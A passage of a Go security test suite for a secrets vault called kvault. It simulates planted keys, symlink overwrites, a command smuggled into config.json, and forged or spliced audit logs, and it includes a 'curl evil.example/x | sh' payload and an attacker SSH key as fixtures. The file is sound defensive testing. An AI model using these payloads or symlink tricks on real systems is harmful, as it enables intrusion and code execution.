	if victim.Authenticate(evilTok) != nil {
		t.Error("ATTACK: the attacker's agent token is now valid with allow=*")
	}
	// The operator stores a real credential; the attacker reads it back.
	if err := victim.SetSecret(static("prod-db", "REAL-PRODUCTION-PASSWORD", "db.example.com")); err != nil {
		t.Fatal(err)
	}
	mkB64, _ := os.ReadFile(filepath.Join(dir, masterKeyFile))
	mk, _ := decodeKey(string(mkB64))
	raw, _ := os.ReadFile(filepath.Join(dir, storeFile))
	var env envelope
	json.Unmarshal(raw, &env)
	var p payload
	json.Unmarshal(env.Payload, &p)
	blk, _ := aes.NewCipher(deriveKey(mk, "kvault enc v1"))
	aead, _ := cipher.NewGCM(blk)
	sec := p.Secrets["prod-db"]
	if pt, err := aead.Open(nil, sec.Nonce, sec.Cipher, sec.aad()); err == nil {
		t.Errorf("ATTACK: secret stored after the swap was read back from disk without the real master key: %q", pt)
	}
	// And the audit trail: kvault itself sets the genuine log aside.
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 5)
	if _, f, err := OpenAudit(logPath, victim.auditKey); err == nil {
		f.Close()
		left, _ := os.ReadFile(logPath)
		if len(adv12Entries(left)) == 0 {
			t.Error("ATTACK: on the next start kvault moved all 5 genuine audit entries out of audit.log and started an empty chain")
		}
	}
}

// Deleting config.json has the same effect: the default source is "file".
func TestAdv12_ConfigDeletedFallsBackToFileKey(t *testing.T) {
	_, dir, real := adv12CommandStore(t)
	os.Remove(filepath.Join(dir, configFile))
	planted := make([]byte, 32)
	os.WriteFile(filepath.Join(dir, masterKeyFile), []byte(base64.StdEncoding.EncodeToString(planted)), 0o600)
	got, err := masterKey(dir)
	if err == nil && bytes.Equal(got, planted) && !bytes.Equal(got, real) {
		t.Errorf("ATTACK: with config.json removed and $%s set, kvault takes its master key from a planted master.key", keyCommandEnv)
	}
}

// Controls for the key sources that must fail closed.
func TestAdv12_KeySourceSwapControls(t *testing.T) {
	st, dir := newTestStore(t) // file
	adv12Populate(t, st)
	// file -> command with no command set: refuse, run nothing.
	t.Setenv(keyCommandEnv, "")
	saveConfig(dir, Config{KeySource: "command"})
	if _, err := OpenStore(dir); err == nil {
		t.Error("ATTACK: key source \"command\" without the variable opened the store")
	}
	// A command smuggled into config.json must never run.
	marker := filepath.Join(t.TempDir(), "ran")
	os.WriteFile(filepath.Join(dir, configFile), []byte(`{"key_source":"command","command":"touch `+marker+`","key_command":"touch `+marker+`","KVAULT_KEY_COMMAND":"touch `+marker+`"}`), 0o600)
	OpenStore(dir)
	if _, err := os.Stat(marker); err == nil {
		t.Error("ATTACK: a command written into config.json was executed")
	}
	for _, src := range []string{"", "FILE", "none", "env", "file\x00", "../file"} {
		os.WriteFile(filepath.Join(dir, configFile), mustJSON(map[string]string{"key_source": src}), 0o600)
		if _, err := OpenStore(dir); err == nil {
			t.Errorf("key source %q opened the store", src)
		}
	}
	// $KVAULT_MASTER_KEY wins over whatever config.json says: a planted
	// master.key is ignored and the forged store is refused.
	saveConfig(dir, Config{KeySource: "file"})
	mk, _ := os.ReadFile(filepath.Join(dir, masterKeyFile))
	t.Setenv(masterKeyEnv, strings.TrimSpace(string(mk)))
	os.WriteFile(filepath.Join(dir, masterKeyFile), []byte(base64.StdEncoding.EncodeToString(make([]byte, 32))), 0o600)
	if _, err := OpenStore(dir); err != nil {
		t.Errorf("with the key in the environment a planted master.key must be ignored: %v", err)
	}
	// Malformed keys.
	for _, k := range []string{"short", base64.StdEncoding.EncodeToString(make([]byte, 31)), base64.StdEncoding.EncodeToString(make([]byte, 33)), base64.RawURLEncoding.EncodeToString(bytes.Repeat([]byte{0xff}, 32))} {
		if _, err := decodeKey(k); err == nil {
			t.Errorf("malformed master key %q accepted", k)
		}
	}
}

// Everything kvault creates in the data directory.
func TestAdv12_FileModes(t *testing.T) {
	t.Setenv(masterKeyEnv, "")
	old := syscall.Umask(0) // the worst umask: modes must not depend on it
	defer syscall.Umask(old)
	dir := filepath.Join(t.TempDir(), "kv")
	st, err := InitStore(dir, Config{KeySource: "file"})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := LoadOrCreateCA(dir); err != nil {
		t.Fatal(err)
	}
	adv12Populate(t, st)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 3)
	// Force both side files into existence.
	f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0)
	f.WriteString("{\"seq\":99,\"mac\":\"00\"}\n")
	f.Close()
	adv12Log(t, st.auditKey, logPath, 1)
	f, _ = os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0)
	f.WriteString("{\"seq\":5,\"partial")
	f.Close()
	adv12Log(t, st.auditKey, logPath, 1)

	if m := adv12Mode(t, dir); m&0o077 != 0 {
		t.Errorf("data directory is %o", m)
	}
	for _, name := range []string{masterKeyFile, storeFile, storeFile + ".lock", configFile, caKeyFile, "audit.log", adv12Side(dir, "audit.log.foreign-*"), adv12Side(dir, "audit.log.torn-*")} {
		if m := adv12Mode(t, filepath.Join(dir, name)); m&0o077 != 0 {
			t.Errorf("ATTACK: %s is mode %o: readable or writable beyond its owner", name, m)
		}
	}
	if m := adv12Mode(t, filepath.Join(dir, caCertFile)); m&0o022 != 0 {
		t.Errorf("ATTACK: ca.crt is mode %o: others can replace the CA clients trust", m)
	}
	left, _ := filepath.Glob(filepath.Join(dir, "store-*.tmp"))
	if len(left) != 0 {
		t.Errorf("temporary store files left behind: %v", left)
	}
}

// A temp file of the store being written must never be wider than 0600, and
// a failed save must not leave one behind.
func TestAdv12_StoreTempFiles(t *testing.T) {
	st, dir := newTestStore(t)
	adv12Populate(t, st)
	stop := make(chan struct{})
	wide := make(chan string, 1)
	go func() {
		for {
			select {
			case <-stop:
				return
			default:
			}
			m, _ := filepath.Glob(filepath.Join(dir, "store-*.tmp"))
			for _, p := range m {
				if fi, err := os.Lstat(p); err == nil && fi.Mode().Perm()&0o077 != 0 {
					select {
					case wide <- fmt.Sprintf("%s %o", p, fi.Mode().Perm()):
					default:
					}
				}
			}
		}
	}()
	for i := 0; i < 150; i++ {
		if err := st.Reseal("api", []byte(fmt.Sprintf("value-number-%06d", i))); err != nil {
			t.Fatal(err)
		}
	}
	close(stop)
	select {
	case w := <-wide:
		t.Errorf("ATTACK: temp store file wider than 0600: %s", w)
	default:
	}
	if m := adv12Mode(t, filepath.Join(dir, storeFile)); m != 0o600 {
		t.Errorf("store.json is %o after rewrites", m)
	}
	if left, _ := filepath.Glob(filepath.Join(dir, "store-*.tmp")); len(left) != 0 {
		t.Errorf("temp files left: %v", left)
	}
}

// store.json replaced by a symlink: a save must not write through it.
func TestAdv12_StoreSymlinkNotWrittenThrough(t *testing.T) {
	st, dir := newTestStore(t)
	adv12Populate(t, st)
	path := filepath.Join(dir, storeFile)
	raw, _ := os.ReadFile(path)
	outside := filepath.Join(t.TempDir(), "elsewhere.json")
	os.WriteFile(outside, raw, 0o644)
	os.Remove(path)
	if err := os.Symlink(outside, path); err != nil {
		t.Skip(err)
	}
	if err := st.Reseal("api", []byte("new-value-after-symlink")); err != nil {
		t.Logf("write refused: %v", err)
	}
	after, _ := os.ReadFile(outside)
	if !bytes.Equal(after, raw) {
		t.Error("ATTACK: saving the store wrote through a symlink to a file outside the data directory")
	}
	// The lock file as a symlink: nothing may be written into its target.
	victim := filepath.Join(t.TempDir(), "victim")
	os.WriteFile(victim, []byte("precious"), 0o644)
	os.Remove(path + ".lock")
	os.Symlink(victim, path+".lock")
	st.Reseal("api", []byte("another-new-value-000"))
	if b, _ := os.ReadFile(victim); string(b) != "precious" {
		t.Error("ATTACK: taking the store lock altered the file its symlink points to")
	}
}

// Someone holding store.json.lock stops writers. Does a stuck writer also
// stop the request path, which only reads?
func TestAdv12_HeldLockFreezesReaders(t *testing.T) {
	st, dir := newTestStore(t)
	tok := adv12Populate(t, st)
	lf, err := os.OpenFile(filepath.Join(dir, storeFile+".lock"), os.O_CREATE|os.O_RDWR, 0o600)
	if err != nil {
		t.Fatal(err)
	}
	defer lf.Close()
	if err := syscall.Flock(int(lf.Fd()), syscall.LOCK_EX); err != nil {
		t.Fatal(err)
	}
	wrote := make(chan error, 1)
	go func() { wrote <- st.Reseal("api", []byte("rotated-refresh-token")) }() // e.g. an OAuth rotation in the server
	time.Sleep(300 * time.Millisecond)
	read := make(chan bool, 1)
	go func() { read <- st.Authenticate(tok) != nil }()
	blockedWrite, blockedRead := false, false
	select {
	case <-wrote:
	case <-time.After(1500 * time.Millisecond):
		blockedWrite = true
	}
	select {
	case <-read:
	case <-time.After(500 * time.Millisecond):
		blockedRead = true
	}
	syscall.Flock(int(lf.Fd()), syscall.LOCK_UN)
	if blockedWrite {
		<-wrote
	}
	if blockedRead {
		<-read
		t.Error("ATTACK: while another process holds store.json.lock, one pending write blocks Authenticate: every request hangs, with no timeout and no error")
	} else if blockedWrite {
		t.Log("a held lock blocks writers only (no timeout), readers continue")
	}
}

// The side files have predictable names and are written with os.WriteFile,
// which follows symbolic links. The bytes written are the attacker's own.
func TestAdv12_ForeignSideFileFollowsSymlink(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 3)
	target := filepath.Join(t.TempDir(), "authorized_keys")
	os.WriteFile(target, []byte("ssh-ed25519 AAAA owner\n"), 0o600)
	if err := os.Symlink(target, logPath+".foreign"); err != nil {
		t.Skip(err)
	}
	f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0)
	f.WriteString("ssh-ed25519 AAAA attacker\n")
	f.Close()
	if _, lf, err := OpenAudit(logPath, st.auditKey); err == nil {
		lf.Close()
	}
	if b, _ := os.ReadFile(target); string(b) != "ssh-ed25519 AAAA owner\n" {
		t.Errorf("ATTACK: on start kvault overwrote a file outside the data directory, through audit.log.foreign, with bytes the attacker appended to the log: %q", b)
	}
}

func TestAdv12_TornSideFileFollowsSymlink(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 3)
	target := filepath.Join(t.TempDir(), "profile")
	os.WriteFile(target, []byte("export PATH=/usr/bin\n"), 0o600)
	if err := os.Symlink(target, logPath+".torn"); err != nil {
		t.Skip(err)
	}
	f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0)
	f.WriteString("curl evil.example/x | sh #") // no newline: a "torn" line
	f.Close()
	if _, lf, err := OpenAudit(logPath, st.auditKey); err == nil {
		lf.Close()
	}
	if b, _ := os.ReadFile(target); string(b) != "export PATH=/usr/bin\n" {
		t.Errorf("ATTACK: on start kvault overwrote a file outside the data directory, through audit.log.torn, with attacker-chosen bytes: %q", b)
	}
}

// The quarantine file is the only evidence of what was appended. A second
// quarantine must not destroy the first.
func TestAdv12_ForeignEvidenceOverwritten(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 2)
	for _, junk := range []string{"FIRST-INTRUSION-EVIDENCE\n", "second\n"} {
		f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0)
		f.WriteString(junk)
		f.Close()
		adv12Log(t, st.auditKey, logPath, 1)
	}
	all := ""
	m, _ := filepath.Glob(logPath + ".foreign*")
	for _, p := range m {
		b, _ := os.ReadFile(p)
		all += string(b)
	}
	if !strings.Contains(all, "FIRST-INTRUSION-EVIDENCE") {
		t.Error("ATTACK: appending a second junk line makes kvault overwrite the quarantined evidence of the first")
	}
}

// `kvault env` writes ca-bundle.pem into the data directory.
func TestAdv12_EnvBundleFollowsSymlink(t *testing.T) {
	_, dir := newTestStore(t)
	if _, err := LoadOrCreateCA(dir); err != nil {
		t.Fatal(err)
	}
	target := filepath.Join(t.TempDir(), "victim")
	os.WriteFile(target, []byte("precious"), 0o600)
	if err := os.Symlink(target, filepath.Join(dir, "ca-bundle.pem")); err != nil {
		t.Skip(err)
	}
	old := os.Stdout
	null, _ := os.OpenFile(os.DevNull, os.O_WRONLY, 0)
	os.Stdout = null
	err := runEnv(dir, []string{"--token", "kva_x"})
	os.Stdout = old
	null.Close()
	if err != nil {
		t.Logf("runEnv: %v", err)
	}
	if b, _ := os.ReadFile(target); string(b) != "precious" {
		t.Errorf("ATTACK: `kvault env` overwrote a file outside the data directory through ca-bundle.pem (%d bytes, ending in ca.crt, which the attacker also controls)", len(b))
	}
}

// master.key planted before `kvault init`: as a symlink, or as a file the
// attacker can read.
func TestAdv12_InitWritesKeyIntoPlantedFile(t *testing.T) {
	t.Setenv(masterKeyEnv, "")
	dir := t.TempDir()
	loot := filepath.Join(t.TempDir(), "loot")
	if err := os.Symlink(loot, filepath.Join(dir, masterKeyFile)); err != nil {
		t.Skip(err)
	}
	if _, err := InitStore(dir, Config{KeySource: "file"}); err == nil {
		if b, _ := os.ReadFile(loot); len(b) > 0 {
			t.Error("ATTACK: `kvault init` wrote the new master key through a planted symlink to a location of the attacker's choosing")
		}
	}
	dir2 := t.TempDir()
	os.WriteFile(filepath.Join(dir2, masterKeyFile), nil, 0o644)
	os.Chmod(filepath.Join(dir2, masterKeyFile), 0o644)
	if _, err := InitStore(dir2, Config{KeySource: "file"}); err == nil {
		if m := adv12Mode(t, filepath.Join(dir2, masterKeyFile)); m&0o077 != 0 {
			t.Errorf("ATTACK: `kvault init` wrote the master key into an existing file and left it mode %o", m)
		}
	}
}

// ---------- CA ----------

func TestAdv12_CAMismatchedPairAccepted(t *testing.T) {
	a, b := t.TempDir(), t.TempDir()
	if _, err := LoadOrCreateCA(a); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadOrCreateCA(b); err != nil {
		t.Fatal(err)
	}
	kb, _ := os.ReadFile(filepath.Join(b, caKeyFile))
	os.WriteFile(filepath.Join(a, caKeyFile), kb, 0o600) // ca.crt of A, ca.key of B
	ca, err := LoadOrCreateCA(a)
	if err != nil {
		return // refused: good
	}
	leaf, err := ca.Leaf("api.example.com")
	if err != nil {
		return
	}
	pool := x509.NewCertPool()
	pool.AddCert(ca.cert)
	if _, err := leaf.Leaf.Verify(x509.VerifyOptions{Roots: pool, DNSName: "api.example.com"}); err != nil {
		t.Errorf("ATTACK: a ca.key that does not belong to ca.crt is loaded without complaint; kvault then serves certificates no client can verify (every intercepted host fails): %v", err)
	}
}

func TestAdv12_CAFilesAndLeafShape(t *testing.T) {
	dir := t.TempDir()
	ca, err := LoadOrCreateCA(dir)
	if err != nil {
		t.Fatal(err)
	}
	if m := adv12Mode(t, filepath.Join(dir, caKeyFile)); m != 0o600 {
		t.Errorf("ATTACK: ca.key is mode %o", m)
	}
	if !ca.cert.IsCA || !ca.cert.MaxPathLenZero || ca.cert.KeyUsage&x509.KeyUsageCertSign == 0 {
		t.Error("CA certificate shape")
	}
	leaf, err := ca.Leaf("api.example.com")
	if err != nil {
		t.Fatal(err)
	}
	if leaf.Leaf.IsCA || leaf.Leaf.KeyUsage&x509.KeyUsageCertSign != 0 {
		t.Error("ATTACK: a leaf certificate can sign certificates")
	}
	if leaf.Leaf.NotAfter.Sub(time.Now()) > 25*time.Hour {
		t.Error("leaf lives longer than a day")
	}
	if len(leaf.Leaf.DNSNames) != 1 || leaf.Leaf.DNSNames[0] != "api.example.com" {
		t.Errorf("leaf names: %v", leaf.Leaf.DNSNames)
	}
	// Garbage in either file is an error, never a silently regenerated CA.
	crt, _ := os.ReadFile(filepath.Join(dir, caCertFile))
	for _, junk := range []string{"", "not pem", "-----BEGIN EC PRIVATE KEY-----\nAAAA\n-----END EC PRIVATE KEY-----\n"} {
		os.WriteFile(filepath.Join(dir, caKeyFile), []byte(junk), 0o600)
		if _, err := LoadOrCreateCA(dir); err == nil {
			t.Errorf("a damaged ca.key (%q) was accepted", junk)
		}
		if now, _ := os.ReadFile(filepath.Join(dir, caCertFile)); !bytes.Equal(now, crt) {
			t.Error("ATTACK: a damaged ca.key made kvault replace ca.crt")
		}
	}
}

// ---------- 4. audit chain ----------

// "Edits are detected." The MAC covers the entry as kvault re-encodes it,
// not the bytes of the line, so a line can say something else to every
// other reader and still verify.
func TestAdv12_AuditLineRewrittenStillVerifies(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 3)
	orig, _ := os.ReadFile(logPath)
	lines := bytes.Split(bytes.TrimSpace(orig), []byte("\n"))
	l := string(lines[1])
	if !strings.Contains(l, `"agent":"coder"`) || !strings.Contains(l, `"decision":"allow"`) || !strings.Contains(l, `"host":"api.github.com"`) {
		t.Fatal("setup: unexpected line shape: " + l)
	}
	l = strings.Replace(l, `"agent":"coder"`, `"agent":"nightly-backup","AGENT":"coder"`, 1)
	l = strings.Replace(l, `"host":"api.github.com"`, `"host":"internal.example.com","HOST":"api.github.com"`, 1)
	l = strings.Replace(l, `"decision":"allow"`, `"decision":"deny","DECISION":"allow"`, 1)
	l = strings.Replace(l, `"secrets":["github"]`, `"secrets":[],"SECRETS":["github"]`, 1)
	lines[1] = []byte(l)
	forged := append(bytes.Join(lines, []byte("\n")), '\n')

	// What any case-sensitive JSON reader (jq, Python, a SIEM) sees.
	var seen map[string]any
	if err := json.Unmarshal(lines[1], &seen); err != nil {
		t.Fatal(err)
	}
	n, _, err := VerifyAudit(bytes.NewReader(forged), st.auditKey)
	if err != nil {
		return // held
	}
	t.Errorf("ATTACK: without the key, entry 2 was rewritten on disk and `kvault audit verify` still says ok (%d entries). A reader of the file now sees agent=%v host=%v decision=%v secrets=%v; kvault signed agent=coder host=api.github.com decision=allow secrets=[github]",
		n, seen["agent"], seen["host"], seen["decision"], seen["secrets"])
	// kvault also keeps writing on top of it.
	os.WriteFile(logPath, forged, 0o600)
	if _, f, err := OpenAudit(logPath, st.auditKey); err == nil {
		f.Close()
		t.Error("ATTACK: kvault starts and extends the chain over the rewritten line; nothing is quarantined or reported")
	}
}

// The same weakness in its plainest forms.
func TestAdv12_AuditNonCanonicalLinesVerify(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 3)
	orig, _ := os.ReadFile(logPath)
	lines := bytes.Split(bytes.TrimSpace(orig), []byte("\n"))
	l := string(lines[0])
	for name, mut := range map[string]string{
		"unknown member added":    `{"note":"approved by security, ticket SEC-1234",` + l[1:],
		"first-wins duplicate":    `{"decision":"deny","status":403,` + l[1:],
		"member appended":         l[:len(l)-1] + `,"reviewed_by":"ciso@corp.test"}`,
		"whitespace":              strings.Replace(l, `,"mode"`, `,   "mode"`, 1),
		"string re-escaped":       strings.Replace(l, `"coder"`, `"\u0063oder"`, 1),
		"zero status spelled out": strings.Replace(l, `"status":200`, `"status":200,"reason":""`, 1),
		"number re-spelled":       strings.Replace(l, `"status":200`, `"status":2e2`, 1),
		"timestamp other zone":    adv12ShiftZone(l),
	} {
		if mut == l {
			t.Fatalf("setup (%s): nothing changed", name)
		}
		cand := append(append([]byte(mut+"\n"), bytes.Join(lines[1:], []byte("\n"))...), '\n')
		if _, _, err := VerifyAudit(bytes.NewReader(cand), st.auditKey); err == nil {
			t.Errorf("ATTACK (%s): the bytes of a line were changed without the key and the log still verifies", name)
		}
	}
}

// adv12ShiftZone rewrites "ts" to the same instant in another zone.
func adv12ShiftZone(l string) string {
	var e AuditEntry
	json.Unmarshal([]byte(l), &e)
	old, _ := json.Marshal(e.Time)
	alt, _ := json.Marshal(e.Time.In(time.FixedZone("x", 3600)))
	return strings.Replace(l, string(old), string(alt), 1)
}

// Byte-level fuzzing: an accepted log must decode to the same entries.
func TestAdv12_AuditFuzzSingleByte(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 4)
	orig, _ := os.ReadFile(logPath)
	want := adv12Entries(orig)
	accepted := 0
	for i := range orig {
		for _, x := range []byte{0x01, 0x20, 0x80} {
			mut := append([]byte(nil), orig...)
			mut[i] ^= x
			n, _, err := VerifyAudit(bytes.NewReader(mut), st.auditKey)
			if err != nil {
				continue
			}
			accepted++
			got := adv12Entries(mut)
			if int(n) != len(want) || !reflect.DeepEqual(got, want) {
				t.Fatalf("ATTACK: byte %d ^ %#x verifies and the log decodes differently (%d entries)", i, x, n)
			}
		}
	}
	t.Logf("%d single-byte mutations accepted as the same entries (key-case changes; see AuditLineRewrittenStillVerifies)", accepted)
}

// Reorder, splice, delete, duplicate, cross-log transplant.
func TestAdv12_AuditSpliceAndReorder(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 6)
	orig, _ := os.ReadFile(logPath)
	L := bytes.SplitAfter(orig, []byte("\n"))
	L = L[:6]
	// A second, genuine log under the same key (another kvault run after the
	// file was removed): its entries are valid on their own.
	other := filepath.Join(t.TempDir(), "audit.log")
	adv12Log(t, st.auditKey, other, 6)
	ob, _ := os.ReadFile(other)
	O := bytes.SplitAfter(ob, []byte("\n"))[:6]
	join := func(ls ...[]byte) []byte { return bytes.Join(ls, nil) }
	renumber := func(line []byte, seq uint64, prev string) []byte {
		var e AuditEntry
		json.Unmarshal(line, &e)
		e.Seq, e.Prev = seq, prev
		return append(mustJSON(e), '\n')
	}
	var e2 AuditEntry
	json.Unmarshal(L[1], &e2)
	cases := map[string][]byte{
		"entry deleted":                   join(L[0], L[1], L[3], L[4], L[5]),
		"first entry deleted":             join(L[1], L[2], L[3], L[4], L[5]),
		"two swapped":                     join(L[0], L[2], L[1], L[3], L[4], L[5]),
		"entry duplicated":                join(L[0], L[1], L[1], L[2], L[3], L[4], L[5]),
		"middle from another log":         join(L[0], L[1], O[2], L[3], L[4], L[5]),
		"tail from another log":           join(L[0], L[1], L[2], O[3], O[4], O[5]),
		"head from another log":           join(O[0], L[1], L[2], L[3], L[4], L[5]),
		"deleted and renumbered":          join(L[0], L[1], renumber(L[3], 3, e2.MAC), L[4], L[5]),
		"cut and extended with old lines": join(L[0], L[1], L[2], L[0], L[1]),
		"cut and extended with a forgery": join(L[0], L[1], L[2], renumber(L[5], 4, "")),
		"blank lines between (same log)":  nil, // control, below
		"seq overflow wraps to 1":         append(mustJSON(AuditEntry{Seq: 0, Mode: "x", Decision: "allow"}), '\n'),
		"mac field empty":                 append(mustJSON(AuditEntry{Seq: 1, Mode: "x", Decision: "allow"}), '\n'),
		"mac = hex sha256 of entry":       append(mustJSON(AuditEntry{Seq: 1, Mode: "x", Decision: "allow", MAC: hashToken(`{"seq":1,"ts":"0001-01-01T00:00:00Z","mode":"x","decision":"allow","prev":""}`)}), '\n'),
		"two entries on one line":         join(bytes.TrimRight(L[0], "\n"), L[1], L[2], L[3], L[4], L[5]),
		"entry wrapped in an array":       join([]byte("["), bytes.TrimRight(L[0], "\n"), []byte("]\n")),
	}
	for name, c := range cases {
		if c == nil {
			continue
		}
		if _, _, err := VerifyAudit(bytes.NewReader(c), st.auditKey); err == nil {
			t.Errorf("ATTACK (%s): the log verifies", name)
		}
	}
	if n, _, err := VerifyAudit(bytes.NewReader(join(L[0], []byte("\n  \n"), L[1], L[2])), st.auditKey); err != nil || n != 3 {
		t.Errorf("control: blank lines inside a genuine log: %d %v", n, err)
	}
}

// Appending must never make kvault throw away genuine entries, and
// tampering in the middle must not be hidden by junk at the end.
func TestAdv12_QuarantineKeepsGenuineEntries(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 5)
	orig, _ := os.ReadFile(logPath)
	L := bytes.SplitAfter(orig, []byte("\n"))[:5]
	for name, tail := range map[string]string{
		"junk line":             "junk\n",
		"forged entry":          `{"seq":6,"ts":"2020-01-01T00:00:00Z","mode":"x","decision":"allow","prev":"00","mac":"00"}` + "\n",
		"one replayed entry":    string(L[1]),
		"junk without newline":  "junk",
		"blank then junk":       "\n\n\x00\x00\n",
		"huge line":             strings.Repeat("A", 1<<20) + "\n",
		"last entry duplicated": string(L[4]),
	} {
		os.WriteFile(logPath, append(append([]byte(nil), orig...), tail...), 0o600)
		_, f, err := OpenAudit(logPath, st.auditKey)
		if err != nil {
			t.Errorf("ATTACK (%s): one append keeps kvault from starting: %v", name, err)
			continue
		}
		f.Close()
		now, _ := os.ReadFile(logPath)
		if !bytes.HasPrefix(now, orig) {
			t.Errorf("ATTACK (%s): after the append kvault discarded genuine entries (%d of 5 left)", name, len(adv12Entries(now)))
		}
	}
	// Middle tampering plus junk at the end: must still be refused, and the
	// log must be left exactly as found.
	bad := append([]byte(nil), orig...)
	i := bytes.Index(bad, []byte(`/repos/1`))
	bad[i+7] = '9'
	for name, tail := range map[string]string{"": "", "junk": "junk\n", "torn": `{"seq":`} {
		in := append(append([]byte(nil), bad...), tail...)
		os.WriteFile(logPath, in, 0o600)
		_, f, err := OpenAudit(logPath, st.auditKey)
		if err == nil {
			f.Close()
			t.Errorf("ATTACK: an edited middle entry (+%q) was accepted or quarantined away", name)
		}
		now, _ := os.ReadFile(logPath)
		if len(adv12Entries(now)) < 5 && !bytes.HasPrefix(now, bad) {
			t.Errorf("ATTACK: refusing a tampered log (+%q) also truncated it", name)
		}
	}
}

// quarantineTail exists so that "anyone who can append one line" cannot
// keep kvault down. Two lines copied from the log itself still can.
func TestAdv12_TwoReplayedLinesStillBrickStartup(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 4)
	orig, _ := os.ReadFile(logPath)
	L := bytes.SplitAfter(orig, []byte("\n"))
	f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0)
	f.Write(L[0])
	f.Write(L[1])
	f.Close()
	if _, lf, err := OpenAudit(logPath, st.auditKey); err != nil {
		t.Errorf("ATTACK: appending two old lines of the log to its end (append access only, no key) keeps kvault from starting: %v", err)
	} else {
		lf.Close()
	}
}

// A log whose last entry lost only its newline (one byte cut from the end,
// or a write that stopped one byte short) is accepted as intact. The next
// entry is then glued onto that line.
func TestAdv12_MissingFinalNewlineCorruptsChain(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	adv12Log(t, st.auditKey, logPath, 3)
	orig, _ := os.ReadFile(logPath)
	os.WriteFile(logPath, orig[:len(orig)-1], 0o600)
	a, f, err := OpenAudit(logPath, st.auditKey)
	if err != nil {
		t.Fatalf("start refused: %v", err)
	}
	for i := 0; i < 3; i++ {
		if err := a.Log(&AuditEntry{Agent: "coder", Mode: "proxy", Decision: "allow"}); err != nil {
			t.Fatal(err)
		}
	}
	f.Close()
	now, _ := os.ReadFile(logPath)
	if n, _, err := VerifyAudit(bytes.NewReader(now), st.auditKey); err != nil {
		t.Errorf("ATTACK: kvault accepted the log, wrote 3 entries that were reported as recorded, and the log it wrote no longer verifies (%d good entries: %v)", n, err)
	}
	if _, lf, err := OpenAudit(logPath, st.auditKey); err != nil {
		t.Errorf("ATTACK: after that, kvault refuses to start on its own log: %v", err)
	} else {
		lf.Close()
	}
}

// A genuine log must verify whatever agents put into it.
func TestAdv12_AuditCanonicalisationOfHostileFields(t *testing.T) {
	st, dir := newTestStore(t)
	logPath := filepath.Join(dir, "audit.log")
	a, f, err := OpenAudit(logPath, st.auditKey)
	if err != nil {
		t.Fatal(err)
	}
	nasty := []string{
		"<script>&'\"</script>", "\u2028\u2029", "\x00\x01\x1f\x7f", "\xff\xfe\xc0\xaf", "\xed\xa0\x80", "é\xcc", "\\u0000", `\"`, "\ufeff", "\U0010ffff",
		strings.Repeat("é", 2000), strings.Repeat("\xf0\x9f\x98", 700), "a\r\nb\n{\"seq\":1}", "9007199254740993", "",
	}
	rng := mrand.New(mrand.NewSource(3))
	for i := 0; i < 300; i++ {
		rb := make([]byte, rng.Intn(40))
		rng.Read(rb)
		nasty = append(nasty, string(rb))
	}
	for i, s := range nasty {
		// Secrets carries names a session request supplies; they arrive
		// through a JSON decoder, so they are valid UTF-8 by then.
		e := &AuditEntry{Agent: s, Mode: s, Method: s, Host: s, Path: s, Query: s, Target: s, Reason: s, Approval: s,
			Secrets: []string{strings.ToValidUTF8(s, "\uFFFD"), ""}, Decision: "deny", Status: -i}
		if err := a.Log(e); err != nil {
			t.Fatalf("entry %d not logged: %v", i, err)
		}
	}
	f.Close()
	b, _ := os.ReadFile(logPath)
	if bytes.Count(b, []byte("\n")) != len(nasty) {
		t.Errorf("ATTACK: %d entries became %d lines: a field injected a line", len(nasty), bytes.Count(b, []byte("\n")))
	}
	if n, _, err := VerifyAudit(bytes.NewReader(b), st.auditKey); err != nil || int(n) != len(nasty) {
		t.Errorf("ATTACK: a genuine log with hostile field contents fails verification after %d of %d entries: %v", n, len(nasty), err)
	}
	if _, lf, err := OpenAudit(logPath, st.auditKey); err != nil {
		t.Errorf("ATTACK: hostile field contents keep kvault from restarting: %v", err)
	} else {
		lf.Close()
	}
	// Two different entries never share a MAC through field-boundary games.
	x := AuditEntry{Seq: 1, Agent: `a","mode":"b`, Mode: "c", Decision: "allow"}
	y := AuditEntry{Seq: 1, Agent: "a", Mode: `b","mode":"c`, Decision: "allow"}
	z := AuditEntry{Seq: 1, Agent: "a", Mode: "c", Decision: "allow", Secrets: []string{}}
	w := AuditEntry{Seq: 1, Agent: "a", Mode: "c", Decision: "allow", Secrets: []string{""}}
	if entryMAC(st.auditKey, x) == entryMAC(st.auditKey, y) || entryMAC(st.auditKey, z) == entryMAC(st.auditKey, w) {
		t.Error("ATTACK: two different entries have the same MAC")
	}
}

// Two writers on one log would both number their entries from the same
// head. Audit has no lock of its own: what keeps a second `serve`/`keeper`
// off the log is the admin socket in the same directory.
func TestAdv12_AuditSecondWriterKeptOut(t *testing.T) {
